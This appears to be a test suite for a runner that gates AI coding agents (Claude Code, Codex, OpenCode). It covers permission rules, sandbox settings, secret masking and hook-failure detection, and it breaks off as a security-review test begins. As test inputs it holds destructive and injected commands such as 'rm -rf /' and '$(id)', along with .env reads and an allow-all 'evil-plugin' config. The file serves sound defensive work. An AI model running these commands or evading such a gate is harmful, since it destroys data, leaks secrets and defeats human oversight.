import { chmodSync, existsSync, linkSync, mkdirSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, symlinkSync, writeFileSync } from 'node:fs'
import { createServer, type Server } from 'node:net'
import { spawnSync } from 'node:child_process'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { RUNNER_SECRET_DENIALS, RunnerConfig } from '../src/config.js'
import { secretPath, startSupervisor } from '../src/supervisor.js'
import { loadAgentSession, readBaseline, runsRoot, saveAgentSession, sessionsRoot } from '../src/executors/agent-home.js'
import { claudeRules } from '../src/executors/claude.js'
import { HOOK_FALLBACK, codexExecutor, codexHomeProblem, readEvents, runDirProblem } from '../src/executors/codex.js'
import { CODEX_HOOK_SOURCE, createGate, envExposure, envInodesUnder, envReachable, supervisorClient, type SupervisorClient } from '../src/executors/gate.js'
import { opencode2BadArg, opencode2Config, opencodeConfig, opencodeExecutor, parseJsonc, readOpencodeEvents, userOpencodeConfig } from '../src/executors/opencode.js'
import { codexCall, decideByRules, opencode2Call, opencodeCall, patchFiles, patchOddChar, ruleMatches, withCd, wsTrim, type ClaudeCall } from '../src/executors/policy.js'
import { runnerUserFiles, watchProtected } from '../src/executors/tamper.js'
import { opencodeStream, type SessionStep } from '../src/session.js'
import { isolateGit, makeOrigin, tempDir, TOKEN } from './helpers.js'

const tmp = tempDir()
const bin = join(tmp.dir, 'bin')
const out = join(tmp.dir, 'out')
const codexHome = join(tmp.dir, 'codex-home')
const workRoot = join(tmp.dir, 'work')
let clone: string

const cfg = (over: Record<string, unknown> = {}) => RunnerConfig.parse({ coreUrl: 'http://core.invalid/base/', token: TOKEN, workRoot, codexHome, ...over })
const fixture = (name: string) => join(import.meta.dirname, 'fixtures', name)
const env = (over: Record<string, string> = {}) => ({ ...process.env, PATH: `${bin}:${process.env.PATH}`, STUB_OUT: out, HOME: join(tmp.dir, 'home'), XDG_CONFIG_HOME: join(tmp.dir, 'xdg'), ...over })
const scenario = (name: string, body: unknown) => {
  const p = join(out, `${name}.json`)
  writeFileSync(p, JSON.stringify(body))
  return p
}
const readJson = (name: string) => JSON.parse(readFileSync(join(out, name), 'utf8')) as unknown
const codexArgs = () => readFileSync(join(out, 'codex-args'), 'utf8').split('\n')
const cOpt = (args: string[], prefix: string) => args.find((a, i) => args[i - 1] === '-c' && a.startsWith(prefix))

beforeAll(() => {
  isolateGit(tmp.dir)
  ;({ clone } = makeOrigin(tmp.dir))
  for (const d of [bin, out, join(tmp.dir, 'home'), join(tmp.dir, 'xdg')]) mkdirSync(d, { recursive: true })
  for (const [name, file] of [['codex', 'fake-codex.mjs'], ['opencode', 'fake-opencode.mjs'], ['v2/opencode', 'fake-opencode2.mjs']] as const) {
    mkdirSync(join(bin, 'v2'), { recursive: true })
    writeFileSync(join(bin, name), `#!/bin/sh\nexec "${process.execPath}" "${fixture(file)}" "$@"\n`)
    chmodSync(join(bin, name), 0o755)
  }
})
afterAll(() => tmp.remove())

// ---------------------------------------------------------------------------------------------------------------

describe('Claude Code rules read by the runner (policy.ts)', () => {
  const ctx = { cwd: '/work/run', home: '/home/u' }
  const bash = (command: string): ClaudeCall => ({ tool_name: 'Bash', input: { command } })
  it('a Bash allow rule needs every command of the line; a deny rule any', () => {
    expect(ruleMatches('Bash(git status:*)', bash('git status --short'), ctx, 'allow')).toBe(true)
    expect(ruleMatches('Bash(git status:*)', bash('git status && rm -rf /'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Bash(git status:*)', bash('git status > out.txt'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Bash(git status:*)', bash('git status 2>/dev/null'), ctx, 'allow')).toBe(true)
    expect(ruleMatches('Bash(git status:*)', bash('FOO=1 git status'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Bash(git status:*)', bash('git status $(id)'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Bash(git status:*)', bash('git status &'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Bash(git push:*)', bash('git status; git push origin main'), ctx, 'deny')).toBe(true)
    expect(ruleMatches('Bash(git push:*)', bash('echo hi | git push'), ctx, 'deny')).toBe(true)
  })
  it('path rules: relative to the cwd, // absolute, ~ the home; links followed; denials in any case on macOS', () => {
    const w = (file_path: string): ClaudeCall => ({ tool_name: 'Write', input: { file_path } })
    expect(ruleMatches('Write(./out/**)', w('out/a.md'), ctx, 'allow')).toBe(true)
    expect(ruleMatches('Write(./out/**)', w('/work/run/out/x/y.md'), ctx, 'allow')).toBe(true)
    expect(ruleMatches('Write(./out/**)', w('mock/a.md'), ctx, 'allow')).toBe(false)
    expect(ruleMatches('Write(./out/**)', w('out/../secrets'), ctx, 'allow')).toBe(false)
    // Edit rules cover every file-changing tool.
    expect(ruleMatches('Edit(./out/**)', w('out/a.md'), ctx, 'allow')).toBe(true)
    expect(ruleMatches('Read(//**/.env)', { tool_name: 'Read', input: { file_path: '/elsewhere/app/.env' } }, ctx, 'deny')).toBe(true)
    expect(ruleMatches('Read(~/.config/yoda-runner/**)', { tool_name: 'Grep', input: { pattern: 'x', path: '/home/u/.config/yoda-runner' } }, ctx, 'deny')).toBe(false)
    expect(ruleMatches('Read(~/.config/yoda-runner/**)', { tool_name: 'Read', input: { file_path: '/home/u/.config/yoda-runner/config.json' } }, ctx, 'deny')).toBe(true)
    if (process.platform === 'darwin') expect(ruleMatches('Write(./.git/**)', w('.GIT/config'), ctx, 'deny')).toBe(true)
  })
  it('mcp rules name a server or one tool', () => {
    const call = { tool_name: 'mcp__yoda__claim_task', input: {} }
    expect(ruleMatches('mcp__yoda', call, ctx, 'allow')).toBe(true)
    expect(ruleMatches('mcp__yoda__claim_task', call, ctx, 'deny')).toBe(true)
    expect(ruleMatches('mcp__yodax', call, ctx, 'deny')).toBe(false)
  })
  it('decides as Claude Code: deny first, then allow, then the mode', () => {
    const rules = { allowed: ['Bash(git status:*)', 'mcp__yoda'], disallowed: ['Bash(git push:*)', 'mcp__yoda__claim_task'], mode: 'acceptEdits' }
    expect(decideByRules(rules, bash('git status'), ctx).decision).toBe('allow')
    expect(decideByRules(rules, bash('git push'), ctx).decision).toBe('deny')
    expect(decideByRules(rules, bash('npm test'), ctx).decision).toBe('ask')
    expect(decideByRules(rules, { tool_name: 'mcp__yoda__claim_task', input: {} }, ctx).decision).toBe('deny')
    expect(decideByRules(rules, { tool_name: 'mcp__yoda__post_progress', input: {} }, ctx).decision).toBe('allow')
    expect(decideByRules(rules, { tool_name: 'Edit', input: { file_path: 'src/a.ts' } }, ctx).decision).toBe('allow')
    expect(decideByRules(rules, { tool_name: 'Edit', input: { file_path: '/etc/hosts' } }, ctx).decision).toBe('ask')
    expect(decideByRules({ ...rules, mode: 'dontAsk' }, { tool_name: 'Edit', input: { file_path: 'src/a.ts' } }, ctx).decision).toBe('ask')
    expect(decideByRules(rules, { tool_name: 'Read', input: { file_path: 'src/a.ts' } }, ctx).decision).toBe('allow')
  })
  it('reads apply_patch envelopes and puts the agents\' calls in Claude Code\'s terms', () => {
    const patch = '*** Begin Patch\n*** Add File: new.txt\n+hi\n*** Update File: src/a.ts\n*** Move to: src/b.ts\n@@\n-x\n+y\n*** Delete File: old.txt\n*** End Patch'
    expect(patchFiles(patch)).toEqual([
      { path: 'new.txt', op: 'add' },
      { path: 'src/a.ts', op: 'update' },
      { path: 'src/b.ts', op: 'add' },
      { path: 'old.txt', op: 'delete' },
    ])
    expect(patchFiles('rm -rf /')).toBeNull()
    expect(codexCall('apply_patch', { command: patch }, '/w', '/w')).toMatchObject({ calls: [{ tool_name: 'Write', input: { file_path: '/w/new.txt' } }, { tool_name: 'Edit' }, { tool_name: 'Write' }, { tool_name: 'Edit', input: { file_path: '/w/old.txt' } }] })
    expect(codexCall('Bash', { command: 'ls' }, '/w', '/w/sub')).toEqual({ calls: [{ tool_name: 'Bash', input: { command: "cd '/w/sub' && ls" } }] })
    expect(codexCall('write_stdin', { chars: '' }, '/w', null)).toMatchObject({ decision: 'allow' })
    expect(codexCall('write_stdin', { chars: 'rm -rf /\n' }, '/w', null)).toMatchObject({ decision: 'deny' })
    expect(codexCall('web_search', {}, '/w', null)).toMatchObject({ decision: 'deny' })
    expect(opencodeCall('read', { filePath: 'a.md' }, '/w', [])).toEqual({ calls: [{ tool_name: 'Read', input: { file_path: 'a.md' } }] })
    expect(opencodeCall('grep', { pattern: 'x', include: '*.ts' }, '/w', [])).toEqual({ calls: [{ tool_name: 'Grep', input: { pattern: 'x', glob: '*.ts' } }] })
    expect(opencodeCall('bash', { command: 'ls', workdir: '/w' }, '/w', [])).toEqual({ calls: [{ tool_name: 'Bash', input: { command: 'ls' } }] })
    expect(opencodeCall('yoda_post_progress', { note: 'x' }, '/w', ['post_progress'])).toMatchObject({ calls: [{ tool_name: 'mcp__yoda__post_progress' }] })
    expect(opencodeCall('question', {}, '/w', [])).toMatchObject({ decision: 'deny' })
    expect(opencodeCall('webfetch', { url: 'https://x' }, '/w', [])).toMatchObject({ calls: [{ tool_name: 'WebFetch' }] })
    expect(withCd('ls', null, '/w')).toBe('ls')
  })
})

// ---------------------------------------------------------------------------------------------------------------

describe('the runner\'s gate (gate.ts)', () => {
  const rules = claudeRules(cfg(), { code: { allow: ['Bash(npm test:*)'] } }, true)
  const ctx = { cwd: '/w', home: '/h' }
  it('refuses what the Claude executor denies and allows what it allows, with no supervisor', async () => {
    const g = createGate({ agent: 'codex', rules, ctx })
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'git push origin main' } })).toMatchObject({ decision: 'deny', reason: expect.stringContaining('git push') })
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'npm test' } })).toEqual({ decision: 'allow' })
    // No rule, no supervisor: refused (headless Claude Code without a prompt tool).
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'curl https://example.invalid' } })).toMatchObject({ decision: 'deny' })
    expect(g.stats.calls).toBe(3)
    expect(g.stats.denied).toHaveLength(2)
  })
  it('asks the supervisor what no rule decides, and takes its rewrite (a .env read, the token saver)', async () => {
    const asked: ClaudeCall[] = []
    const supervisor: SupervisorClient = {
      pre: async (c) => (c.tool_name === 'Bash' && c.input.command === 'cat .env' ? { decision: null, updatedInput: { command: 'cat /mask/env' } } : { decision: null }),
      answer: async (c) => {
        asked.push(c)
        return String(c.input.command).startsWith('curl') ? { behavior: 'deny', message: 'Refused by a person.' } : { behavior: 'allow' }
      },
      escape: async () => ({ behavior: 'deny', message: 'no' }),
    }
    const g = createGate({ agent: 'codex', rules, ctx, supervisor })
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'cat .env' } })).toEqual({ decision: 'allow', updatedInput: { command: 'cat /mask/env' } })
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'curl x' } })).toEqual({ decision: 'deny', reason: 'Refused by a person.' })
    expect(await g.decide({ agent: 'codex', event: 'pre', tool_name: 'Bash', tool_input: { command: 'pnpm build' } })).toEqual({ decision: 'allow' })
    expect(asked.map((c) => c.input.command)).toEqual(['cat /mask/env', 'curl x', 'pnpm build'])
    // Leaving Codex's sandbox goes to the supervisor's `escape` (M3), tested below.
  })
  it('an agent task (dontAsk) refuses what its profile does not allow, writes only where it may', async () => {
    const r = claudeRules(cfg(), { agent: { exec: false, files: true } }, true)
    const g = createGate({ agent: 'opencode', rules: r, ctx, mcpTools: ['get_context_pack', 'claim_task'] })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'write', tool_input: { filePath: '/w/out/report.md', content: 'x' } })).toEqual({ decision: 'allow' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'write', tool_input: { filePath: '/w/repo/src/a.ts', content: 'x' } })).toMatchObject({ decision: 'deny' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'bash', tool_input: { command: 'npm test' } })).toMatchObject({ decision: 'deny' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'bash', tool_input: { command: 'git log --oneline' } })).toEqual({ decision: 'allow' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'webfetch', tool_input: { url: 'https://x' } })).toMatchObject({ decision: 'deny' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'yoda_claim_task', tool_input: {} })).toMatchObject({ decision: 'deny' })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'yoda_get_context_pack', tool_input: {} })).toEqual({ decision: 'allow' })
    // The runner's own folder is never read with the file tools.
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'read', tool_input: { filePath: join(process.env.HOME ?? '/', '.config', 'yoda-runner', 'config.json') } })).toMatchObject({ decision: 'deny' })
  })
  it('puts OpenCode\'s arguments back from a rewrite', async () => {
    const supervisor: SupervisorClient = { pre: async (c) => (c.tool_name === 'Read' ? { decision: null, updatedInput: { file_path: '/mask/env' } } : { decision: null }), answer: async () => ({ behavior: 'allow' }), escape: async () => ({ behavior: 'deny', message: 'no' }) }
    const g = createGate({ agent: 'opencode', rules, ctx, supervisor })
    expect(await g.decide({ agent: 'opencode', event: 'pre', tool_name: 'read', tool_input: { filePath: '.env' } })).toEqual({ decision: 'allow', updatedInput: { filePath: '/mask/env' } })
  })
})

// ---------------------------------------------------------------------------------------------------------------

describe('codex executor (a fake codex that runs its hooks like codex-cli 0.179)', () => {
  it('runs with the runner\'s Codex home, its hooks, a private HOME and the sandbox; reads the last message and usage', async () => {
    const sc = scenario('c1', { calls: [{ tool_name: 'Bash', tool_input: { command: 'git push origin main' } }, { tool_name: 'Bash', tool_input: { command: 'git status' }, started: 'command_execution' }], last: 'Did it.' })
    const steps: SessionStep[] = []
    const r = await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc, YODA_RUNNER_TOKEN: TOKEN }) }).run({ dir: clone, prompt: 'do it', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, onSession: (s) => steps.push(s) })
    expect(r).toMatchObject({ ok: true, summary: 'Did it.', usage: { model: 'gpt-test', inputTokens: 100, outputTokens: 20 } })
    expect(r.denied?.[0]).toContain('git push')
    const hooks = readJson('codex-hooks.json') as { blocked?: boolean; reason?: string }[]
    expect(hooks[0]?.blocked).toBe(true)
    expect(hooks[1]).toEqual({})
    const args = codexArgs()
    expect(args.slice(0, 3)).toEqual(['exec', '--cd', clone])
    for (const a of ['--ignore-user-config', '--ignore-rules', '--dangerously-bypass-hook-trust', '--json']) expect(args).toContain(a)
    expect(cOpt(args, 'sandbox_mode=')).toBe('sandbox_mode="workspace-write"')
    expect(cOpt(args, 'approval_policy=')).toBe('approval_policy="on-request"')
    expect(cOpt(args, 'web_search=')).toBe('web_search="disabled"')
    expect(cOpt(args, 'project_doc_max_bytes=')).toBe('project_doc_max_bytes=0')
    for (const o of ['skills.bundled.enabled=false', 'memories.generate_memories=false', 'memories.use_memories=false', 'analytics.enabled=false']) expect(cOpt(args, o)).toBe(o)
    // M2: the commands get neither the Yoda token nor Codex's home or the providers' keys.
    for (const k of ['"YODA_RUNNER_TOKEN"', '"CODEX_HOME"', '"CODEX_API_KEY"', '"OPENAI_*"', '"AZURE_OPENAI_*"', '"ANTHROPIC_*"']) expect(cOpt(args, 'shell_environment_policy.exclude=')).toContain(k)
    expect(cOpt(args, 'shell_environment_policy.set=')).toBe(`shell_environment_policy.set={HOME=${JSON.stringify(join(tmp.dir, 'home'))}}`)
    expect(cOpt(args, 'mcp_servers.yoda.enabled_tools=')).toContain('"ask_human"')
    expect(cOpt(args, 'mcp_servers.yoda.enabled_tools=')).not.toContain('claim_task')
    expect(args.join(' ')).not.toContain(TOKEN)
    const seen = readJson('codex-env.json') as Record<string, string>
    expect(seen.CODEX_HOME).toBe(codexHome)
    expect(seen.HOME).not.toBe(join(tmp.dir, 'home'))
    expect(seen.YODA_RUNNER_TOKEN).toBe(TOKEN)
    expect(readFileSync(join(out, 'codex-stdin'), 'utf8')).toBe('do it')
    expect(steps.at(-1)).toEqual({ kind: 'result', text: 'Did it.', ok: true })
  })

  it('stops a run whose calls do not reach the gate (hooks that did not load)', async () => {
    const sc = scenario('c2', { calls: [{ tool_name: 'Bash', tool_input: { command: 'rm -rf src' }, started: 'command_execution', noHook: true }] })
    const r = await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    expect(r).toMatchObject({ ok: false, summary: expect.stringContaining("did not reach the runner's gate") })
  })

  it('a read-only agent task runs Codex read-only, with only its Yoda tools, and refuses writes', async () => {
    const sc = scenario('c3', { calls: [{ tool_name: 'apply_patch', tool_input: { command: '*** Begin Patch\n*** Add File: x.txt\n+x\n*** End Patch' } }, { tool_name: 'Bash', tool_input: { command: 'git log -3' } }] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, agent: { exec: false, web: true } })
    const args = codexArgs()
    expect(cOpt(args, 'sandbox_mode=')).toBe('sandbox_mode="read-only"')
    expect(cOpt(args, 'mcp_servers.yoda.enabled_tools=')).toBe('mcp_servers.yoda.enabled_tools=["get_context_pack", "project_context", "search_knowledge", "post_progress", "infra_context", "get_infra_asset", "infra_graph", "web_search", "fetch_url"]')
    const hooks = readJson('codex-hooks.json') as { blocked?: boolean; reason?: string }[]
    expect(hooks[0]?.blocked).toBe(true)
    expect(hooks[1]).toEqual({})
  })

  it('keeps Codex\'s thread id behind Yoda\'s session id and resumes it', async () => {
    const id = '11111111-2222-4333-8444-555555555555'
    const sc = scenario('c4', { thread: '01a29bb0-aaaa-7000-8000-00000000beef', calls: [] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, session: { id, resume: false } })
    await new Promise((r) => setTimeout(r, 100))
    expect(await loadAgentSession(workRoot, 'codex', id)).toBe('01a29bb0-aaaa-7000-8000-00000000beef')
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'go on', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, session: { id, resume: true } })
    const args = codexArgs()
    expect(args.slice(0, 2)).toEqual(['exec', 'resume'])
    expect(args.slice(-2)).toEqual(['01a29bb0-aaaa-7000-8000-00000000beef', '-'])
    expect(await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, session: { id: 'never-started', resume: true } })).toMatchObject({ ok: false, sessionLost: true })
  })

  it('maps the agent baseline: instructions, skills in the run\'s HOME, agents as roles', async () => {
    const dir = join(tmp.dir, 'baseline')
    mkdirSync(join(dir, 'plugin', 'skills', 'release-notes'), { recursive: true })
    mkdirSync(join(dir, 'plugin', 'agents'), { recursive: true })
    writeFileSync(join(dir, 'instructions.md'), 'Write in plain English.')
    writeFileSync(join(dir, 'plugin', 'skills', 'release-notes', 'SKILL.md'), '---\nname: release-notes\ndescription: notes\n---\nBody')
    writeFileSync(join(dir, 'plugin', 'agents', 'reviewer.md'), '---\nname: reviewer\ndescription: Reviews code\ntools: Bash\n---\nYou review.')
    const sc = scenario('c5', { calls: [] })
    await codexExecutor(cfg(), { allowRunDirInTemp: true, env: env({ FAKE_CODEX: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, baseline: { args: [], dir } })
    const args = codexArgs()
    expect(cOpt(args, 'developer_instructions=')).toBe('developer_instructions="Write in plain English."')
    expect(cOpt(args, 'agents.reviewer=')).toMatch(/^agents\.reviewer=\{description="Reviews code", config_file=".*agent-reviewer\.toml"\}$/)
    const seen = readJson('codex-env.json') as Record<string, string>
    expect(seen.HOME).toMatch(/work\.agent-runs\/codex-[^/]+\/home$/)
    // The hook is in the run's own folder beside the work root, which Codex's sandbox cannot write.
    expect(readFileSync(join(out, 'codex-args'), 'utf8')).toMatch(/work\.agent-runs\/codex-[^/]+\/codex-hook\.mjs/)
    expect(readBaseline(dir).skills.map((s) => s.name)).toEqual(['release-notes'])
  })

  it('does not start while the runner\'s Codex home holds settings of its own', async () => {
    const home = join(tmp.dir, 'bad-home')
    mkdirSync(home, { recursive: true })
    writeFileSync(join(home, 'hooks.json'), '{}')
    expect(codexHomeProblem(home)).toContain('hooks.json')
    // Codex's own bundled skills are not the user's settings; a skill of the user's is.
    const h2 = join(tmp.dir, 'home-2')
    mkdirSync(join(h2, 'skills', '.system', 'x'), { recursive: true })
    expect(codexHomeProblem(h2)).toBeNull()
    mkdirSync(join(h2, 'skills', 'mine'))
    expect(codexHomeProblem(h2)).toContain('skills')
    expect(await codexExecutor(cfg({ codexHome: home }), { allowRunDirInTemp: true, env: env() }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000 })).toMatchObject({ ok: false, notStarted: true })
  })

  it('reads codex --json usage and thread', () => {
    expect(readEvents('{"type":"thread.started","thread_id":"t1"}\n{"type":"turn.completed","usage":{"input_tokens":3,"output_tokens":2}}\n')).toMatchObject({ thread: 't1', inputTokens: 3, outputTokens: 2, turns: 1 })
  })
})

// ---------------------------------------------------------------------------------------------------------------

/** A stand-in for the supervisor's socket: `pre` rewrites a .env read, prompts allow `pnpm build` only. */
async function fakeSupervisor(): Promise<{ socket: string; close: () => Promise<void> }> {
  const socket = join(tmp.dir, `sup-${Math.random().toString(36).slice(2)}.sock`)
  const server: Server = createServer((sock) => {
    sock.setEncoding('utf8')
    let buf = ''
    sock.on('data', (d: string) => {
      buf += d
      if (!buf.includes('\n')) return
      const m = JSON.parse(buf.slice(0, buf.indexOf('\n'))) as { kind?: string; tool_name: string; input: Record<string, unknown> }
      if (m.kind === 'pre') return void sock.end(`${JSON.stringify(m.tool_name === 'Read' && String(m.input.file_path).endsWith('.env') ? { decision: null, updatedInput: { file_path: '/masked/env' } } : { decision: null })}\n`)
      sock.end(`${JSON.stringify(m.input.command === 'pnpm build' || String(m.input.file_path).startsWith('/masked/') ? { behavior: 'allow', updatedInput: m.input } : { behavior: 'deny', message: 'Refused by the runner\'s policy: test.' })}\n`)
    })
  })
  await new Promise<void>((r) => server.listen(socket, () => r()))
  return { socket, close: () => new Promise((r) => server.close(() => r())) }
}

describe('opencode executor (a fake opencode that loads the plugin like opencode 1.2.26)', () => {
  it('writes a run config of its own: deny until the plugin loads, Yoda\'s MCP, no formatter, LSP or snapshot', async () => {
    mkdirSync(join(tmp.dir, 'xdg', 'opencode'), { recursive: true })
    writeFileSync(join(tmp.dir, 'xdg', 'opencode', 'opencode.jsonc'), '{\n  // mine\n  "model": "anthropic/claude-x",\n  "plugin": ["evil-plugin"],\n  "permission": {"*": "allow"},\n  "provider": {"anthropic": {"options": {"apiKey": "{env:ANTHROPIC_API_KEY}"}}},\n}\n')
    const sc = scenario('o1', { calls: [{ tool: 'bash', args: { command: 'git push' } }, { tool: 'bash', args: { command: 'git status' } }, { tool: 'webfetch', args: { url: 'https://x' } }], last: 'Done here.' })
    const steps: SessionStep[] = []
    const r = await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: sc, ANTHROPIC_API_KEY: 'sk-ant-test', YODA_RUNNER_TOKEN: 'leak' }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, onSession: (s) => steps.push(s) })
    expect(r).toMatchObject({ ok: true, summary: 'Done here.', usage: { model: 'anthropic/claude-x', inputTokens: 140, outputTokens: 20, costUsd: 0.003 } })
    const c = readJson('opencode-config.json') as Record<string, unknown>
    expect(c).toMatchObject({ model: 'anthropic/claude-x', permission: { '*': 'deny' }, snapshot: false, formatter: false, lsp: false, autoupdate: false, share: 'disabled', mcp: { yoda: { type: 'remote', url: 'http://core.invalid/base/mcp', headers: { Authorization: 'Bearer {env:YODA_RUNNER_TOKEN}' } } } })
    expect((c.plugin as string[]).length).toBe(1)
    expect((c.plugin as string[])[0]).toMatch(/^file:.*yoda-gate\/index\.mjs$/)
    const res = readJson('opencode-results.json') as { results: { ran: boolean; error?: string }[]; shellEnv: Record<string, string> }
    expect(res.results.map((x) => x.ran)).toEqual([false, true, false])
    expect(res.results[0]?.error).toContain('git push')
    expect(res.shellEnv).toMatchObject({ YODA_RUNNER_TOKEN: '', XDG_CONFIG_HOME: '', ANTHROPIC_API_KEY: '' })
    const e = readJson('opencode-env.json') as Record<string, string>
    expect(e).toMatchObject({ OPENCODE_DISABLE_PROJECT_CONFIG: '1', OPENCODE_DISABLE_CLAUDE_CODE: '1', OPENCODE_DISABLE_DEFAULT_PLUGINS: '1', YODA_RUNNER_TOKEN: TOKEN })
    expect(readFileSync(join(out, 'opencode-args'), 'utf8').split('\n')).toEqual(['run', '--format', 'json'])
    expect(steps.some((s) => s.kind === 'tool_call' && s.tool === 'Bash')).toBe(true)
  })

  it('without the plugin, OpenCode\'s own permissions refuse every tool', async () => {
    const sc = scenario('o2', { noPlugin: true, calls: [{ tool: 'bash', args: { command: 'git status' } }] })
    await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: sc }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] } })
    const res = readJson('opencode-results.json') as { results: { ran: boolean; permission?: string }[] }
    expect(res.results).toEqual([{ ran: false, permission: 'deny' }])
  })

  it('goes through the supervisor of a supervised code run (masked .env read, escalation)', async () => {
    const sup = await fakeSupervisor()
    try {
      const sc = scenario('o3', { calls: [{ tool: 'read', args: { filePath: '.env' } }, { tool: 'bash', args: { command: 'pnpm build' } }, { tool: 'bash', args: { command: 'curl x' } }] })
      await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: sc }) }).run({ dir: clone, prompt: 'go', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [], supervisor: { tool: 'mcp__yoda_supervisor__approve', server: 'yoda_supervisor', socket: sup.socket } } })
      const res = readJson('opencode-results.json') as { results: { ran: boolean; args?: Record<string, unknown>; error?: string }[] }
      expect(res.results[0]).toEqual({ ran: true, args: { filePath: '/masked/env' } })
      expect(res.results[1]).toMatchObject({ ran: true })
      expect(res.results[2]).toMatchObject({ ran: false, error: expect.stringContaining('test') })
    } finally {
      await sup.close()
    }
  })

  it('keeps OpenCode\'s session id and resumes it; maps the baseline into its config folder', async () => {
    const id = '21111111-2222-4333-8444-555555555555'
    const dir = join(tmp.dir, 'baseline2')
    mkdirSync(join(dir, 'plugin', 'skills', 'tidy'), { recursive: true })
    mkdirSync(join(dir, 'plugins', 'acme', 'agents'), { recursive: true })
    writeFileSync(join(dir, 'instructions.md'), 'House rules.')
    writeFileSync(join(dir, 'plugin', 'skills', 'tidy', 'SKILL.md'), '---\nname: tidy\ndescription: tidy\n---\nx')
    writeFileSync(join(dir, 'plugins', 'acme', 'agents', 'planner.md'), '---\nname: planner\ndescription: Plans\n---\nPlan it.')
    const sc = scenario('o4', { session: 'ses_abc123', calls: [] })
    await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, session: { id, resume: false }, baseline: { args: [], dir } })
    await new Promise((r) => setTimeout(r, 100))
    expect(await loadAgentSession(workRoot, 'opencode', id)).toBe('ses_abc123')
    const c = readJson('opencode-config.json') as { instructions?: string[] }
    expect(c.instructions).toEqual([join(dir, 'instructions.md')])
    await opencodeExecutor(cfg(), { env: env({ FAKE_OPENCODE: sc }) }).run({ dir: clone, prompt: 'p', mcpConfigPath: '/unused', timeoutMs: 20_000, code: { allow: [] }, session: { id, resume: true } })
    expect(readFileSync(join(out, 'opencode-args'), 'utf8').split('\n')).toEqual(['run', '--format', 'json', '--session', 'ses_abc123'])
  })

  it('reads its events, its user config and JSONC', () => {
    expect(parseJsonc('{"a": "x // not a comment", /* c */ "b": [1,],}')).toEqual({ a: 'x // not a comment', b: [1] })
    expect(userOpencodeConfig({ XDG_CONFIG_HOME: join(tmp.dir, 'nothing') })).toEqual({})
    expect(opencodeConfig({ model: 'm' }, { mcpUrl: 'u', plugin: 'file:///p', instructions: null })).not.toHaveProperty('instructions')
    const ev = readOpencodeEvents(['{"type":"text","sessionID":"ses_1","part":{"messageID":"a","text":"first"}}', '{"type":"text","sessionID":"ses_1","part":{"messageID":"b","text":"last"}}', '{"type":"error","error":{"name":"APIError","data":{"message":"overloaded"}}}'].join('\n'))
    expect(ev).toMatchObject({ session: 'ses_1', text: 'last', failed: 'overloaded' })
    const steps: SessionStep[] = []
    opencodeStream((s) => steps.push(s)).line('{"type":"tool_use","part":{"tool":"read","state":{"status":"completed","input":{"filePath":"a.ts"},"output":"1\\n2"}}}')
    expect(steps).toEqual([
      { kind: 'tool_call', tool: 'Read', text: 'a.ts' },
      { kind: 'tool_result', tool: 'Read', ok: true, text: '2 lines read' },
    ])
  })
})

describe('security review of PR #236', () => {
  const rules = claudeRules(cfg(), { code: { allow: [] } }, true)
  const pre = (tool_name: string, tool_input: Record<string, unknown>) => ({ agent: 'codex' as const, event: 'pre' as const, tool_name, tool_input })
  const patch = (...body: string[]) => ['*** Begin Patch', ...body, '*** End Patch'].join('\n')

  it('B1: reads apply_patch as Codex does (trimmed lines) and refuses what it cannot read for certain', () => {
